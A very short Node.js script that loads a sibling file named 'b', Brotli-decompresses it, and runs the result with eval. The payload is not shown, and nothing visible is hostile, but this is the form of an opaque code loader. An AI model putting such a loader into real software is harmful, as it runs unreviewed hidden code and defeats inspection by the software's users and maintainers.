let F=
require('fs'),
Z=
require('zlib'),
P=
__dirname,
B=F.readFileSync(
P+'/b'),
d=''+Z.brotliDecompressSync(B)
eval(d)
